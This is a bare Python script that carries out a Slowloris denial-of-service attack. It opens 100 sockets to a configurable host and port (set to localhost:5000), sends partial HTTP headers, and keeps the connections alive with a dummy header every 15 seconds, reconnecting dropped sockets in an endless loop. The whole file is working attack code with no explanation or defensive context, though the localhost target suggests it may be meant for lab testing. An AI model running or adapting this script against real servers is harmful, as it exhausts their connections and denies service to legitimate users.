
import socket
import time
import threading

TARGET_HOST = "127.0.0.1"
TARGET_PORT = 5000
SOCKET_COUNT = 100

def init_socket():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(4)
    s.connect((TARGET_HOST, TARGET_PORT))
    s.send(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\n")
    return s

def slowloris():
    sockets = []
    for _ in range(SOCKET_COUNT):
        try:
            s = init_socket()
            sockets.append(s)
        except:
            continue

    print(f"Created {len(sockets)} sockets. Sending slow headers...")

    while True:
        for s in list(sockets):
            try:
                s.send(b"X-a: b\r\n")
            except:
                sockets.remove(s)
                try:
                    s = init_socket()
                    sockets.append(s)
                except:
                    pass
        time.sleep(15)

threading.Thread(target=slowloris).start()
